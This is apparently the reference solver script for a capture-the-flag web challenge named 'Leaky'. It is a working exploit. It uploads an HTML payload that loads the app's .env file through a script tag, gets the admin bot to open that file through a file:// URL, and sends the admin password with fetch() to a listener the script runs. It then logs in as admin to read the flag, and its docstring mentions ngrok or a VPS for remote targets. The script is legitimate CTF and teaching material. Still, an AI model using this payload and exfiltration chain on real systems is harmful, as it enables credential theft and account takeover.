#!/usr/bin/env python3
"""
Reference solver for Leaky.

The admin's password is never given to anyone - it's a random 32-char string
baked into /opt/app/.env at image build time. The only route to it:

1. Log in as any regular (non-admin) user - their credentials are handed out
   by the platform, not discoverable from the app itself.
2. Upload an .html page. `isFilenameSafe`/`isASCII` only constrain the name
   and character set, not what the page actually does.
3. POST /report with a `file://` URL instead of `http(s)://`. The endpoint
   only checks the path ends in ".html" - it never restricts the scheme.
4. The bot (Selenium/Chrome) runs in the *same container* as the app, so a
   `file:///opt/app/uploads/<name>.html` URL is a real, readable path on its
   own filesystem. A `<script src="../.env">` tag on that page is a classic
   "load a non-JS text file as a script" trick: the browser fetches the
   sibling .env file and executes its contents - `ADMIN_PASSWORD="..."` is
   already valid JavaScript (a global assignment) - with no origin
   restriction, because this is plain `<script src>` subresource loading,
   not a fetch()/XHR call (which *would* be blocked for file:// origins).
5. A second inline <script> immediately exfiltrates that now-global variable
   to an attacker-controlled HTTP endpoint, since outbound fetch() from a
   file:// page to a remote http(s) origin is unrestricted.
6. Log in as `admin` with the leaked password and read /admin/flag.

Usage:
    pip install requests
    python3 writeup/solve.py --connection-info localhost:4242 \\
        --username osorin --password TyQg9X6rMu \\
        --exfil-host host.docker.internal --exfil-port 9999

`--exfil-host` must be an address the *target container* can reach. For a
locally built/tested instance (make test), `host.docker.internal` works
because src/docker-compose.yaml maps it to the host gateway. Against a real
remote deployment, swap it for a publicly reachable listener (ngrok, a VPS
you control, etc.) - the challenge container cannot reach back to your
laptop's private IP over the internet.
"""
import argparse
import http.server
import sys
import threading
import time
import urllib.parse

import requests


def start_listener(host, port):
    captured = {}

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            params = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
            if "pw" in params:
                captured["pw"] = params["pw"][0]
            self.send_response(200)
            self.end_headers()

        def log_message(self, *a):
            pass

    server = http.server.HTTPServer((host, port), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return captured, server


def build_payload(exfil_host, exfil_port):
    return (
        '<script src="../.env"></script>\n'
        "<script>\n"
        f'  fetch("http://{exfil_host}:{exfil_port}/leak?pw=" + '
        'encodeURIComponent(typeof ADMIN_PASSWORD !== "undefined" ? ADMIN_PASSWORD : "undefined-var"));\n'
        "</script>\n"
    )


def solve(url, username, password, exfil_host, exfil_port, listen_host, wait_seconds):
    session = requests.Session()
    session.auth = (username, password)

    captured, _server = start_listener(listen_host, exfil_port)

    payload = build_payload(exfil_host, exfil_port)
    r = session.post(f"{url}/upload", files={"file": ("exploit.html", payload, "text/html")})
    r.raise_for_status()
    body = r.json()
    if body.get("status") != "success":
        print(f"[!] upload failed: {body}")
        sys.exit(1)
    filename = body["filename"]
    print(f"[*] uploaded payload as /uploads/{filename}")

    file_url = f"file:///opt/app/uploads/{filename}"
    r = session.post(f"{url}/report", json={"path": file_url})
    r.raise_for_status()
    print(f"[*] reported {file_url} -> {r.json()}")

    print(f"[*] waiting up to {wait_seconds}s for the exfil callback...")
    deadline = time.time() + wait_seconds
    while time.time() < deadline and "pw" not in captured:
        time.sleep(0.2)

    if "pw" not in captured:
        print("[!] no callback received - check --exfil-host is reachable from the target container")
        sys.exit(1)

    admin_password = captured["pw"]
    print(f"[+] leaked ADMIN_PASSWORD: {admin_password}")

    r = requests.get(f"{url}/admin/flag", auth=("admin", admin_password))
    r.raise_for_status()
    result = r.json()
    if "flag" in result and result["flag"].startswith("HUH"):
        print(f"[+] FLAG: {result['flag']}")
    else:
        print(f"[!] unexpected /admin/flag response: {result}")
        sys.exit(1)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--connection-info", help="host:port, e.g. localhost:4242")
    parser.add_argument("--url", default="http://localhost:4242", help="target base URL")
    parser.add_argument("--username", default="osorin", help="any non-admin account's username")
    parser.add_argument("--password", default="TyQg9X6rMu", help="that account's password")
    parser.add_argument("--exfil-host", default="host.docker.internal",
                         help="address the TARGET CONTAINER uses to reach this script's listener")
    parser.add_argument("--exfil-port", type=int, default=9999)
    parser.add_argument("--listen-host", default="0.0.0.0", help="address this script binds its listener to")
    parser.add_argument("--wait", type=int, default=15, help="seconds to wait for the exfil callback")
    args = parser.parse_args()

    url = f"http://{args.connection_info}" if args.connection_info else args.url
    solve(url.rstrip("/"), args.username, args.password, args.exfil_host, args.exfil_port, args.listen_host, args.wait)
